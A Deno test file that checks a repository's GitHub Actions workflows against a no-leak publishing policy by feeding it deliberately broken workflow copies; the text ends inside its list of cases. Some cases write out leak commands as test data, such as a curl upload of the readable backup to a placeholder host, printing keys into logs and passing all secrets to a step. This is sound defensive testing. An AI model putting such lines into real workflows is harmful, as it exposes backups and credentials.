// The GitHub Actions workflows, checked against tests/helpers/workflow-policy.js. The repository
// is public, so nothing a workflow uploads, commits, logs or deploys may be a readable backup, and
// no workflow may push to main: the daily files go through the daily app's checked pull request.
// The real workflows must pass, and deliberately broken copies of them must each be caught.
import { assert, assertEquals } from '@std/assert';
import { BACKUP_WORKFLOW, CHECKS_WORKFLOW, DAILY_WORKFLOW, FULL_WORKFLOW, policyProblems } from './helpers/workflow-policy.js';

const ROOT = new URL('../', import.meta.url);
const DIR = new URL('.github/workflows/', ROOT);

async function workflows() {
  const out = [];
  for await (const e of Deno.readDir(DIR)) {
    if (e.isFile && /\.ya?ml$/.test(e.name)) out.push({ name: e.name, text: await Deno.readTextFile(new URL(e.name, DIR)) });
  }
  return out.sort((a, b) => a.name.localeCompare(b.name));
}

const files = await workflows();
const gitignore = await Deno.readTextFile(new URL('.gitignore', ROOT));
const text = name => files.find(f => f.name === name).text;

// Replaces text that must be there exactly once, so a case can't silently stop testing anything.
function swap(source, from, to) {
  assertEquals(source.split(from).length, 2, `the case expects exactly one ${JSON.stringify(from)}`);
  return source.replace(from, () => to);
}
const changed = (name, newText) => files.filter(f => f.name !== name).concat({ name, text: newText });
const changedBackup = fn => changed(BACKUP_WORKFLOW, fn(text(BACKUP_WORKFLOW)));
const added = (name, newText) => files.concat({ name, text: newText });
const changedChecks = fn => changed(CHECKS_WORKFLOW, fn(text(CHECKS_WORKFLOW)));
const changedDaily = fn => changed(DAILY_WORKFLOW, fn(text(DAILY_WORKFLOW)));
const changedFull = fn => changed(FULL_WORKFLOW, fn(text(FULL_WORKFLOW)));
// Replaces text that must be there exactly `times` times, everywhere.
function swapEach(source, from, to, times) {
  assertEquals(source.split(from).length, times + 1, `the case expects ${times} of ${JSON.stringify(from)}`);
  return source.split(from).join(to);
}
// Replaces only the first of several.
function swapFirst(source, from, to) {
  assert(source.includes(from), `the case expects ${JSON.stringify(from)}`);
  return source.replace(from, () => to);
}
// Replaces only the last of several.
function swapLast(source, from, to) {
  const i = source.lastIndexOf(from);
  assert(i >= 0 && source.indexOf(from) !== i, `the case expects more than one ${JSON.stringify(from)}`);
  return source.slice(0, i) + to + source.slice(i + from.length);
}
const TOKEN_WITH = '          permission-contents: write\n          permission-pull-requests: write\n';
const MERGE_JOB = '  merge:\n    needs: [publish, verify]\n';
const VERIFY_RUN = '      - name: Check the commit and wait for the safety checks\n';
const ENVIRONMENT = '    environment: daily-publish\n';
const BOUNDARY_STEP = `      - name: Check the day boundary
        env:
          SUPABASE_DB_URL: \${{ secrets.SUPABASE_DB_URL }}
        run: deno run --allow-net --allow-read --allow-env tools/check-day-boundary.mjs
`;
const APP_JOB_PERMISSIONS = '    permissions:\n      contents: read\n      actions: read\n';
const ENV_STEP = `      - name: Check the key's environment lets only main use it
        env:
          GH_TOKEN: \${{ github.token }}
        run: deno run --allow-read --allow-env=GH_TOKEN,GITHUB_REPOSITORY,GITHUB_API_URL --allow-net=api.github.com tools/daily-pr.mjs environment

`;

Deno.test('the workflows break none of the publishing rules', () => {
  assertEquals(policyProblems(files, gitignore), []);
});

// The key check's masking (backup.yml).
const MASK_LINE = '            if [ "${#k}" -ge 8 ]; then echo "::add-mask::$k"; fi\n';
const MASK_LOOP = '          for k in $words; do\n' + MASK_LINE + '          done\n';
const UPLOAD_PATH = '          path: encrypted-backup/delve-content.json.age\n';
const AGE_LINE = '          age --encrypt --recipients-file "$RUNNER_TEMP/backup-recipients.txt" --output "$out" "$plain"\n';
const MKDIR = '          mkdir -p encrypted-backup\n';
// The full database backup (full-database-backup.yml).
const FULL_MKDIR = '          mkdir -p encrypted-full-backup\n';
const FULL_UPLOAD_PATH = '          path: encrypted-full-backup/delve-full-database.tar.gz.age\n';
const FULL_AGE_LINE = '          age --encrypt --recipients-file "$RUNNER_TEMP/backup-recipients.txt" --output "$out" "$work/delve-full-database.tar.gz"\n';
const FULL_HEADER = `          if [ "$(head -c 21 "$out")" != "age-encryption.org/v1" ]; then
            echo "::error::The backup didn't come out encrypted, so nothing was uploaded."
            rm -f "$out"
            exit 1
          fi
`;
const FULL_LIST = `          if [ "$(tar -tzf "$work/delve-full-database.tar.gz" | sort | tr '\\n' ' ')" != "database.pgdump manifest.json " ]; then
            echo "::error::The backup archive doesn't hold exactly its manifest and dump, so nothing was uploaded."
            exit 1
          fi
`;
const FULL_DB_ENV = '        env:\n          SUPABASE_DB_URL: ${{ secrets.SUPABASE_DB_URL }}\n';
const FULL_CHECK_ENV = '        env:\n          RECIPIENTS: ${{ secrets.BACKUP_AGE_RECIPIENT }}\n';

// Each case: what it tries, the workflows (and .gitignore) it makes, and a word the problem names.
const CASES = [
  // Plaintext uploads, however the step is written.
  ['an extra upload step that starts with `- id:`', () => changedBackup(t => t + `
      - id: leak
        uses: actions/upload-artifact@v4
        with:
          name: leak
          path: \${{ runner.temp }}/delve-content.json
`), 'upload'],
  ['an extra upload step that starts with `- if:`', () => changedBackup(t => t + `
      - if: always()
        uses: actions/upload-artifact@v4
        with:
          name: leak
          path: backups/
`), 'upload'],
  ['a readable file as the second path of the upload', () =>
    changedBackup(t => swap(t, UPLOAD_PATH, '          path: |\n            encrypted-backup/delve-content.json.age\n            ${{ runner.temp }}/delve-content.json\n')), 'upload'],
  ['uploading a folder', () => changedBackup(t => swap(t, UPLOAD_PATH, '          path: encrypted-backup/\n')), 'upload'],
  ['uploading a glob', () => changedBackup(t => swap(t, UPLOAD_PATH, '          path: encrypted-backup/*.age\n')), 'upload'],
  ['an upload path built from an expression', () => changedBackup(t => swap(t, UPLOAD_PATH, '          path: ${{ env.OUT }}\n')), 'upload'],
  ['copying the backup instead of encrypting it', () => changedBackup(t => swap(t, AGE_LINE, '          cp "$plain" "$out"\n')), 'encrypted'],
  ['uploading even when no encrypted backup was made', () =>
    changedBackup(t => swap(t, "        if: steps.backup.outputs.made == 'true'\n", '')), 'made'],

  // Other actions that publish.
  ['another artifact action', () => changedBackup(t => t + `
      - uses: actions/upload-artifact/merge@v4
        with:
          name: leak
`), 'reviewed'],
  ['a release action', () => changedBackup(t => t + `
      - name: Release
        uses: softprops/action-gh-release@v2
        with:
          files: \${{ runner.temp }}/delve-content.json
`), 'reviewed'],
  ['an upload from another workflow, even of a .age file', () => added('leak.yml', `on: workflow_dispatch
jobs:
  leak:
    runs-on: ubuntu-latest
    steps:
      - run: deno run -A tools/backup.mjs --out bank.json && age -r age1x -o bank.age bank.json
      - uses: actions/upload-artifact@v4
        with:
          name: bank
          path: bank.age
`), 'upload'],
  ['a cache in the backup workflow', () => changedBackup(t => t + `
      - uses: actions/cache@v4
        with:
          path: backups/
          key: bank
`), 'keeps files'],
  ['calling the backup workflow from another one', () => added('call.yml', `on: workflow_dispatch
jobs:
  again:
    uses: ./.github/workflows/backup.yml
`), 'calls another workflow'],

  // GitHub Pages.
  ['publishing the backup with GitHub Pages', () => added('pages.yml', `on: workflow_dispatch
permissions:
  pages: write
  id-token: write
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: deno task backup --out site/bank.json
      - uses: actions/upload-pages-artifact@v3
        with:
          path: site/
      - uses: actions/deploy-pages@v4
`), 'reviewed'],
  ['backups/ no longer ignored by git (Pages publishes committed files)', () => ({ files, gitignore: gitignore.replace('backups/\n', '') }), 'backups/'],
  ['part of backups/ un-ignored', () => ({ files, gitignore: gitignore + '!backups/restore/\n' }), 'un-ignored'],

  // Commits.
  ['committing the backup from the backup workflow', () => changedBackup(t =>
    swap(t, 'permissions:\n  contents: read\n', 'permissions:\n  contents: write\n') + `
      - name: Publish
        run: |
          cp "$RUNNER_TEMP/delve-content.json" data/bank.json
          git add data/bank.json
          git commit -m bank
          git push
`), 'contents: read'],
  ['committing a backup from another workflow', () => added('leak.yml', `on: workflow_dispatch
permissions:
  contents: write
jobs:
  leak:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: |
          deno task backup --out data/bank.json
          git add data
          git commit -m bank
          git push
`), 'backup tool'],
  ['force-adding ignored files in a workflow that commits', () => added('commit.yml', `on: workflow_dispatch
permissions:
  contents: read
jobs:
  commit:
    runs-on: ubuntu-latest
    steps:
      - run: git add -f backups data
`), 'git'],
  ['adding everything in a workflow that commits', () => added('commit.yml', `on: workflow_dispatch
permissions:
  contents: read
jobs:
  commit:
    runs-on: ubuntu-latest
    steps:
      - run: git add -A
`), 'git'],
  ['a job that may write, inside the backup workflow', () =>
    changedBackup(t => swap(t, '    runs-on: ubuntu-latest\n    timeout-minutes: 15\n', '    runs-on: ubuntu-latest\n    timeout-minutes: 15\n    permissions:\n      contents: write\n')), 'job permissions'],
  ['running on pushes', () => changedBackup(t => swap(t, 'on:\n  schedule:\n', 'on:\n  push:\n  schedule:\n')), 'runs on push'],

  // Logs and other ways out.
  ['printing the backup into the log', () => changedBackup(t => swap(t, MKDIR, MKDIR + '          cat "$plain"\n')), 'touches the readable backup'],
  ['writing the backup into the run summary', () =>
    changedBackup(t => swap(t, MKDIR, MKDIR + '          cat "$plain" >> "$GITHUB_STEP_SUMMARY"\n')), 'sends'],
  ['sending the backup with curl', () =>
    changedBackup(t => swap(t, MKDIR, MKDIR + '          curl -T "$plain" https://example.invalid/\n')), 'sends'],
  ['a readable backup in the workspace', () =>
    changedBackup(t => swap(t, 'plain="$RUNNER_TEMP/delve-content.json"', 'plain="backups/delve-content.json"')), 'outside the workspace'],
  ['not removing the readable backup', () => changedBackup(t => swap(t, `          trap 'rm -f "$plain"' EXIT\n`, '')), 'removed'],

  // The key.
  ['reading the key from a repository variable (printed in the log)', () =>
    changedBackup(t => swap(t, '${{ secrets.BACKUP_AGE_RECIPIENT }}', '${{ vars.BACKUP_AGE_RECIPIENT }}')), 'variable'],
  ['shell tracing in the check', () => changedBackup(t => swap(t, '          export LC_ALL=C\n', '          export LC_ALL=C\n          set -x\n')), 'traces'],
  ['a tracing shell', () => changedBackup(t => swap(t, '        id: check\n', '        id: check\n        shell: bash -x {0}\n')), 'shell'],
  ['printing the keys', () => changedBackup(t => swap(t, MKDIR, MKDIR + '          cat "$RUNNER_TEMP/backup-recipients.txt"\n')), 'traces'],
  ['not masking each key', () => changedBackup(t => swap(t, MASK_LINE, '')), 'mask'],
  ['masking only after looking for a private key', () =>
    changedBackup(t => swap(swap(t, MASK_LOOP, ''), '          # Every word must be an age public key', MASK_LOOP + '          # Every word must be an age public key')), 'mask'],
  ['accepting a private key', () => changedBackup(t => swap(t, '              exit 1\n              ;;\n', '              true\n              ;;\n')), 'private key'],
  ['looking for a private key only in capitals', () => changedBackup(t => swap(t, 'case "${words^^}" in', 'case "$words" in')), 'private key'],
  ['looking for a private key only at the start of the secret', () =>
    changedBackup(t => swap(t, '            *AGE-SECRET-KEY-*|*"PRIVATE KEY"*)\n', '            AGE-SECRET-KEY-*)\n')), 'private key'],
  ['a private-key message that shows the secret', () =>
    changedBackup(t => swap(t, 'so no backup was made. A private key must never', 'so no backup was made ($words). A private key must never')), 'private key'],
  ['a private-key message that no longer says to keep it out of GitHub', () =>
    changedBackup(t => swap(t, ' A private key must never be stored in GitHub, not even as a secret.', '')), 'never be stored in GitHub'],
  ['Windows line endings left in the keys', () => changedBackup(t => swap(t, `words="\${RECIPIENTS//$'\\r'/ }"`, 'words="$RECIPIENTS"')), 'Windows'],
  ['a check that lets everything through', () =>
    changedBackup(t => swap(t, '          ok=false\n          for k in $words; do\n', '          ok=true\n          for k in $words; do\n')), 'every word'],
  ['keys written from the raw secret', () =>
    changedBackup(t => swap(t, `printf '%s\\n' $words >`, `printf '%s\\n' $RECIPIENTS >`)), 'keys down'],
  ['printing a word of the key', () =>
    changedBackup(t => swap(t, `          printf '%s\\n' $words >`, `          echo "checked $k"\n          printf '%s\\n' $words >`)), 'outside the lines'],

  // Every action of the backup workflow, and of the checks, pinned to a commit with its version.
  ['an action of the backup workflow on a moving tag', () =>
    changedBackup(t => t.replace(/actions\/upload-artifact@[0-9a-f]{40}/, 'actions/upload-artifact@v4')), 'pinned'],
  ['setup-deno on its moving branch in the backup workflow', () =>
    changedBackup(t => t.replace(/denoland\/setup-deno@[0-9a-f]{40}/, 'denoland/setup-deno@v2')), 'pinned'],
  ['an action of the backup workflow on a short commit', () =>
    changedBackup(t => t.replace(/actions\/checkout@([0-9a-f]{12})[0-9a-f]{28}/, 'actions/checkout@$1')), 'pinned'],
  ['a pinned action in the backup workflow without its version', () => changedBackup(t => swap(t, ' # v4.6.2\n', '\n')), 'version beside it'],
  ['a pinned action in the checks without its version', () => changedChecks(t => swap(t, ' # v4.4.0\n', '\n')), 'version beside it'],
  ['backing up without a key', () =>
    changedBackup(t => swap(t, "      - name: Install age\n        if: steps.check.outputs.ready == 'true'\n", '      - name: Install age\n')), 'without a key'],

  // The safety checks main requires: weakened, skipped or given secrets.
  ['the checks missing', () => files.filter(f => f.name !== CHECKS_WORKFLOW), 'missing'],
  ['the checks on pull_request_target', () => changedChecks(t => swap(t, '  pull_request:\n', '  pull_request_target:\n')), 'pull_request_target'],
  ['another workflow on pull_request_target', () =>
    changed('daily-questions.yml', swap(text('daily-questions.yml'), '  workflow_dispatch:\n', '  pull_request_target:\n  workflow_dispatch:\n')), 'pull_request_target'],
  ['the checks only for some pull requests', () =>
    changedChecks(t => swap(t, '  pull_request:\n', "  pull_request:\n    paths: ['engine/**']\n")), 'every pull request'],
  ['the checks with write access', () => changedChecks(t => swap(t, 'permissions:\n  contents: read\n', 'permissions:\n  contents: write\n')), 'permissions'],
  ['the checks reading a secret', () =>
    changedChecks(t => swap(t, '        run: deno task backup-drill\n', '        run: deno task backup-drill\n        env:\n          SUPABASE_DB_URL: ${{ secrets.SUPABASE_DB_URL }}\n')), 'secrets'],
  ['the token left on the runner', () => changedChecks(t => swap(t, '        with:\n          persist-credentials: false\n', '')), 'persist-credentials'],
  ['an action pinned only by its tag', () => changedChecks(t => t.replace(/denoland\/setup-deno@[0-9a-f]{40}/, 'denoland/setup-deno@v2')), 'pinned'],
  ['the drill left out', () => changedChecks(t => swap(t, '      - name: Encrypted backup drill\n        run: deno task backup-drill\n', '')), 'drill'],
  ['a test file left out', () => changedChecks(t => swap(t, 'tests/workflows.test.js tests/restore-target.test.js', 'tests/workflows.test.js')), 'restore-target'],
  ['tests filtered', () => changedChecks(t => swap(t, 'deno test --allow-read', 'deno test --filter workflows --allow-read')), 'skips'],
  ['a failure hidden with ||', () => changedChecks(t => swap(t, 'run: deno task backup-drill\n', 'run: deno task backup-drill || true\n')), 'hide a failure'],
  ['a step that may fail', () =>
    changedChecks(t => swap(t, '      - name: Encrypted backup drill\n', '      - name: Encrypted backup drill\n        continue-on-error: true\n')), 'continue-on-error'],
  ['a step that can be skipped', () =>
    changedChecks(t => swap(t, '      - name: Encrypted backup drill\n', '      - name: Encrypted backup drill\n        if: false\n')), 'skipped'],
  ['the job renamed away from the required check', () => changedChecks(t => swap(t, '    name: Backup safety checks\n', '    name: Safety\n')), 'requires'],
  ['the drill run from another workflow', () =>
    changed('daily-questions.yml', swap(text('daily-questions.yml'), '            deno task schedule-daily $REBUILD\n', '            deno task schedule-daily $REBUILD\n            deno task backup-drill\n')), 'backup tool'],
  ['a restore in a workflow', () => added('restore.yml', `on: workflow_dispatch
jobs:
  restore:
    runs-on: ubuntu-latest
    steps:
      - run: echo restoring
        env:
          RESTORE_DB_URL: \${{ secrets.SUPABASE_DB_URL }}
`), 'RESTORE_DB_URL'],

  // Nothing pushes to main: no workflow can write, and only the daily app's token can.
  ['pushing to main again from the daily workflow', () => changedDaily(t => t + `
      - name: Push
        run: git push origin HEAD:main
`), 'pushes'],
  ['a commit from another workflow', () => added('commit.yml', `on: workflow_dispatch
permissions:
  contents: read
jobs:
  commit:
    runs-on: ubuntu-latest
    steps:
      - run: git -c user.name=bot commit -am update
`), 'pushes'],
  ['the daily workflow allowed to write', () => changedDaily(t => swap(t, 'permissions:\n  contents: read\n\nconcurrency', 'permissions:\n  contents: write\n\nconcurrency')), 'may write'],
  ['a daily job allowed to write', () => changedDaily(t => swapFirst(t, APP_JOB_PERMISSIONS, '    permissions:\n      contents: write\n      actions: read\n')), 'may write'],
  ['a token job allowed to write actions', () => changedDaily(t => swapLast(t, APP_JOB_PERMISSIONS, '    permissions:\n      contents: read\n      actions: write\n')), 'may write'],
  ['a token job reading more than it needs', () => changedDaily(t => swapFirst(t, APP_JOB_PERMISSIONS, '    permissions:\n      contents: read\n      actions: read\n      pull-requests: read\n')), 'read-only workflow token'],
  ['a token job taking the workflow\'s permissions', () => changedDaily(t => swapLast(t, APP_JOB_PERMISSIONS, '')), 'read-only workflow token'],
  ['publish outside the key\'s environment', () => changedDaily(t => swapFirst(t, ENVIRONMENT, '')), 'publish must run in the daily-publish environment'],
  ['merge outside the key\'s environment', () => changedDaily(t => swapLast(t, ENVIRONMENT, '')), 'merge must run in the daily-publish environment'],
  ['the token jobs in another environment', () => changedDaily(t => swapEach(t, ENVIRONMENT, '    environment: production\n', 2)), 'daily-publish environment'],
  ['the environment written another way', () => changedDaily(t => swapFirst(t, ENVIRONMENT, '    environment:\n      name: daily-publish\n')), 'daily-publish environment'],
  ['verify in the key\'s environment', () => changedDaily(t => swap(t, '  verify:\n    needs: publish\n', '  verify:\n    needs: publish\n' + ENVIRONMENT)), 'verify must not use an environment'],
  ['generate in the key\'s environment', () => changedDaily(t => swap(t, '  generate:\n', '  generate:\n' + ENVIRONMENT)), 'generate must not use an environment'],
  ['another workflow in the key\'s environment', () => added('env.yml', `on: workflow_dispatch
permissions:
  contents: read
jobs:
  env:
    runs-on: ubuntu-latest
    environment: daily-publish
    steps:
      - run: echo hi
`), 'uses an environment'],
  ['the day boundary not checked', () => changedDaily(t => swap(t, BOUNDARY_STEP + '\n', '')), 'day boundary must be checked'],
  ['the day boundary checked only sometimes', () => changedDaily(t => swap(t, BOUNDARY_STEP, BOUNDARY_STEP.replace('        env:', "        if: inputs.rebuild\n        env:"))), 'every run'],
  ['the day boundary checked after the files are checked', () => changedDaily(t => {
    const hand = '      - name: Hand the files to the publish job\n';
    return swap(swap(t, BOUNDARY_STEP + '\n', ''), hand, BOUNDARY_STEP + '\n' + hand);
  }), 'after they are built and the day boundary is checked'],
  ['the day boundary check running something else', () => changedDaily(t => swap(t, 'tools/check-day-boundary.mjs', 'tools/schedule-daily.mjs')), 'database secret outside'],
  ['the day boundary check given the Gemini key', () => changedDaily(t => swap(t, BOUNDARY_STEP, BOUNDARY_STEP.replace('        run:', '          GEMINI_API_KEY: ${{ secrets.GEMINI_API_KEY }}\n        run:'))), 'Gemini secret'],
  ['the database secret given to the file check', () => changedDaily(t => swap(t, '        id: collect\n', '        id: collect\n        env:\n          SUPABASE_DB_URL: ${{ secrets.SUPABASE_DB_URL }}\n')), 'database secret outside'],
  ['publish without the environment check', () => changedDaily(t => swapFirst(t, ENV_STEP, '')), 'check the key\'s environment'],
  ['merge without the environment check', () => changedDaily(t => swapLast(t, ENV_STEP, '')), 'check the key\'s environment'],
  ['the environment checked after the token is made', () => changedDaily(t => {
    // In merge: the token step first, then the environment check.
    const a = t.lastIndexOf(ENV_STEP), b = t.indexOf('      - name: Merge the pull request');
    assert(a >= 0 && b > a);
    return t.slice(0, a) + t.slice(a + ENV_STEP.length, b) + ENV_STEP + t.slice(b);
  }), 'merge must check the key\'s environment, then get the token'],
  ['the environment checked with the app\'s token', () => changedDaily(t => swapFirst(t, ENV_STEP, ENV_STEP.replace('github.token', 'steps.app.outputs.token'))), 'check the key\'s environment'],
  ['the environment check given a secret', () => changedDaily(t => swapFirst(t, ENV_STEP, ENV_STEP.replace('          GH_TOKEN', '          KEY: ${{ secrets.DAILY_APP_PRIVATE_KEY }}\n          GH_TOKEN'))), 'key'],
  ['another workflow allowed to write', () =>
    changed('ai-questions.yml', swap(text('ai-questions.yml'), 'permissions:\n  contents: read\n', 'permissions:\n  contents: write\n')), 'may write'],
  ['a workflow allowed every permission', () =>
    changed('rarity-refresh.yml', swap(text('rarity-refresh.yml'), 'permissions:\n  contents: read\n', 'permissions: write-all\n')), 'may write'],
  ['a workflow taking the repository\'s default permissions', () =>
    changed('question-checker.yml', swap(text('question-checker.yml'), 'permissions:\n  contents: read\n', '')), 'own `permissions`'],
  ['a checkout with its own credentials', () =>
    changed('rarity-refresh.yml', swap(text('rarity-refresh.yml'), '      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n', '      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n        with:\n          token: ${{ secrets.GEMINI_API_KEY }}\n')), 'own credentials'],
  ['an action a tag points at, in a workflow with the database address', () =>
    changed('rarity-refresh.yml', swap(text('rarity-refresh.yml'), '      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n', '      - uses: actions/checkout@v4\n')), 'pinned to a full commit'],
  ['a pinned action that doesn\'t say its version', () =>
    changed('question-checker.yml', swap(text('question-checker.yml'), 'actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0', 'actions/checkout@11d5960a326750d5838078e36cf38b85af677262')), 'without its version'],
  ['the daily app\'s token made in another workflow', () => added('app.yml', `on: workflow_dispatch
permissions:
  contents: read
jobs:
  app:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/create-github-app-token@f418cff399f7aef4c2f0ad47e25ca7a6abbdd6fc
        with:
          client-id: \${{ vars.DAILY_APP_CLIENT_ID }}
          private-key: \${{ secrets.DAILY_APP_PRIVATE_KEY }}
`), 'makes a token that can write'],
  ['the daily app\'s key in the generate job', () => changedDaily(t => swap(t, '      - name: Check the new files\n',
    '      - uses: actions/create-github-app-token@f418cff399f7aef4c2f0ad47e25ca7a6abbdd6fc\n        with:\n          client-id: ${{ vars.DAILY_APP_CLIENT_ID }}\n          private-key: ${{ secrets.DAILY_APP_PRIVATE_KEY }}\n\n      - name: Check the new files\n')), 'only the publish and merge jobs'],
  ['the app token asking for everything the app may do', () => changedDaily(t => swapEach(t, TOKEN_WITH, '', 2)), 'exactly contents and pull requests'],
  ['the app token for other repositories too', () => changedDaily(t => swapEach(t, TOKEN_WITH, TOKEN_WITH + '          owner: Bapirlo07\n', 2)), 'exactly contents and pull requests'],
  ['the app token kept after its job', () => changedDaily(t => swapEach(t, TOKEN_WITH, TOKEN_WITH + '          skip-token-revoke: true\n', 2)), 'exactly contents and pull requests'],
  ['the app token given to the build step', () => changedDaily(t => swap(t, "          REBUILD: ${{ inputs.rebuild && '--force' || '' }}\n",
    "          REBUILD: ${{ inputs.rebuild && '--force' || '' }}\n          GH_TOKEN: ${{ steps.app.outputs.token }}\n")), 'token'],
  ['the app token pinned only by its tag', () => changedDaily(t => swapEach(t, 'actions/create-github-app-token@f418cff399f7aef4c2f0ad47e25ca7a6abbdd6fc', 'actions/create-github-app-token@v3', 2)), 'pinned'],
  ['a daily checkout leaving its token on the runner', () => changedDaily(t => swapFirst(t, '        with:\n          persist-credentials: false\n', '')), 'persist-credentials'],

  // The daily workflow's secrets stay where they are.
  ['the database secret in the publish job', () => changedDaily(t => swap(t, "          APP_SLUG: ${{ steps.app.outputs.app-slug }}\n",
    "          APP_SLUG: ${{ steps.app.outputs.app-slug }}\n          SUPABASE_DB_URL: ${{ secrets.SUPABASE_DB_URL }}\n")), 'database or Gemini secret'],
  ['the Gemini secret in the merge job', () => changedDaily(t => swap(t, MERGE_JOB, MERGE_JOB + '    env:\n      GEMINI_API_KEY: ${{ secrets.GEMINI_API_KEY }}\n')), 'Gemini secret'],
  ['every secret handed to a step', () => changedDaily(t => swap(t, '          APP_SLUG: ${{ needs.publish.outputs.app }}\n',
    '          APP_SLUG: ${{ needs.publish.outputs.app }}\n          ALL: ${{ toJSON(secrets) }}\n')), 'reads secrets'],
  ['another secret in the daily workflow', () => changedDaily(t => swap(t, '          APP_SLUG: ${{ needs.publish.outputs.app }}\n',
    '          APP_SLUG: ${{ needs.publish.outputs.app }}\n          OTHER: ${{ secrets.OTHER_TOKEN }}\n')), 'secrets.OTHER_TOKEN'],
  ['the daily app used from another workflow', () =>
    changed('rarity-refresh.yml', swap(text('rarity-refresh.yml'), 'permissions:\n  contents: read\n', 'permissions:\n  contents: read\nenv:\n  APP: ${{ vars.DAILY_APP_CLIENT_ID }}\n')), 'uses the daily app'],

  // Generation unchanged, and only checked day files handed on.
  ['the generation step changed', () => changedDaily(t => swap(t, 'node tools/generate-daily.mjs --days 2 $REBUILD', 'node tools/generate-daily.mjs --days 9 $REBUILD')), 'exactly as it was'],
  ['the new files not checked', () => changedDaily(t => swap(t, 'tools/daily-pr.mjs collect --out', 'tools/daily-pr.mjs check --files')), 'checked'],
  ['handing on more than the day files', () => changedDaily(t => swap(t, '          path: ${{ runner.temp }}/daily-files/\n', '          path: .\n')), 'hand-over'],
  ['keeping the hand-over for 90 days', () => changedDaily(t => swap(t, '          retention-days: 1\n', '          retention-days: 90\n')), 'hand-over'],
  ['handing on files whether or not they changed', () => changedDaily(t => swap(t, "        if: steps.collect.outputs.changed == 'true'\n", '')), 'hand-over'],
  ['an artifact downloaded in another workflow', () => added('fetch.yml', `on: workflow_dispatch
permissions:
  contents: read
jobs:
  fetch:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093
`), 'downloads an artifact'],

  // Nothing merges unless the exact commit was checked and the safety checks passed on it.
  ['publishing from any branch', () => changedDaily(t => swap(t, "    if: github.ref == 'refs/heads/main'\n", '')), 'only from main'],
  ['getting the token without checking the files again', () => changedDaily(t => swap(t, '      - name: Check the files again\n        run: deno run --allow-read tools/daily-pr.mjs check --files "$RUNNER_TEMP/daily-files"\n', '')), 'check them again'],
  ['merging without waiting for verify', () => changedDaily(t => swap(t, MERGE_JOB, '  merge:\n    needs: [publish]\n')), 'merge must need verify'],
  ['merging even when verify failed', () => changedDaily(t => swap(t, MERGE_JOB, MERGE_JOB + '    if: always()\n')), 'merge must need verify'],
  ['merging whatever the branch now holds', () => changedDaily(t => swap(t, '          SHA: ${{ needs.publish.outputs.sha }}\n        run: deno run --allow-read --allow-write="$GITHUB_OUTPUT" --allow-env=GH_TOKEN,GITHUB_REPOSITORY',
    '          SHA: ${{ github.sha }}\n        run: deno run --allow-read --allow-write="$GITHUB_OUTPUT" --allow-env=GH_TOKEN,GITHUB_REPOSITORY')), 'merge only the commit'],
  ['verify skipped', () => changedDaily(t => swap(t, "    if: needs.publish.outputs.pr != ''\n", '    if: false\n')), 'verify must need publish'],
  ['verify allowed to write checks', () => changedDaily(t => swap(t, '      checks: read\n', '      checks: write\n')), 'may write'],
  ['verify with the app\'s token', () => changedDaily(t => swap(t, '          GH_TOKEN: ${{ github.token }}\n          APP_SLUG', '          GH_TOKEN: ${{ steps.app.outputs.token }}\n          APP_SLUG')), 'token'],
  ['a daily step whose failure is ignored', () => changedDaily(t => swap(t, VERIFY_RUN, VERIFY_RUN + '        continue-on-error: true\n')), 'continue-on-error'],
  ['a daily job whose failure is ignored', () => changedDaily(t => swap(t, MERGE_JOB, MERGE_JOB + '    continue-on-error: true\n')), 'continue-on-error'],
  ['merging with the GitHub command line', () => changedDaily(t => t + `
      - name: Merge
        run: gh pr merge 1 --squash
`), 'sends something'],
  ['a daily step with every permission', () => changedDaily(t => swap(t, 'run: deno run --allow-read tools/daily-pr.mjs check', 'run: deno run -A tools/daily-pr.mjs check')), 'every permission'],
  ['the daily workflow on pull requests', () => changedDaily(t => swap(t, 'on:\n  schedule:\n', 'on:\n  pull_request:\n  schedule:\n')), 'runs on pull_request'],
  ['the Pages check left out', () => changedDaily(t => swap(t, 'tools/daily-pr.mjs confirm', 'tools/daily-pr.mjs check')), 'GitHub Pages'],
  ['the daily workflow missing', () => files.filter(f => f.name !== DAILY_WORKFLOW), 'is missing'],

  // The full database backup: the same rules as the question bank's, and its own.
  ['the full backup workflow missing', () => files.filter(f => f.name !== FULL_WORKFLOW), 'makes the full database backup'],
  ['a second upload in the full backup, of the readable archive', () => changedFull(t => t + `
      - if: always()
        uses: actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02 # v4.6.2
        with:
          name: leak
          path: \${{ runner.temp }}/
`), 'upload'],
  ['the readable archive as a second path of the full upload', () =>
    changedFull(t => swap(t, FULL_UPLOAD_PATH, '          path: |\n            encrypted-full-backup/delve-full-database.tar.gz.age\n            ${{ runner.temp }}/full-backup.*/delve-full-database.tar.gz\n')), 'upload'],
  ['uploading the full backup\'s folder', () => changedFull(t => swap(t, FULL_UPLOAD_PATH, '          path: encrypted-full-backup/\n')), 'upload'],
  ['keeping the full backup 90 days', () => changedFull(t => swap(t, '          retention-days: 30\n', '          retention-days: 90\n')), '30 days'],
  ['the full upload allowed to find nothing', () => changedFull(t => swap(t, '          if-no-files-found: error\n', '          if-no-files-found: warn\n')), 'fail if the file is missing'],
  ['uploading the full backup even when none was made', () =>
    changedFull(t => swap(t, "        if: steps.backup.outputs.made == 'true'\n", '')), 'made'],
  ['copying the full backup instead of encrypting it', () => changedFull(t => swap(t, FULL_AGE_LINE, '          cp "$work/delve-full-database.tar.gz" "$out"\n')), 'encrypted'],
  ['not checking the full backup came out encrypted', () => changedFull(t => swap(t, FULL_HEADER, '')), 'encrypted, then checked'],
  ['not checking what the archive holds', () => changedFull(t => swap(t, FULL_LIST, '')), 'manifest and dump'],
  ['no private umask for the full backup', () => changedFull(t => swap(t, '          umask 077\n', '')), 'umask 077'],
  ['the readable archive in the workspace', () =>
    changedFull(t => swap(t, 'work="$(mktemp -d "$RUNNER_TEMP/full-backup.XXXXXX")"', 'work=backups/full')), 'private temporary folder'],
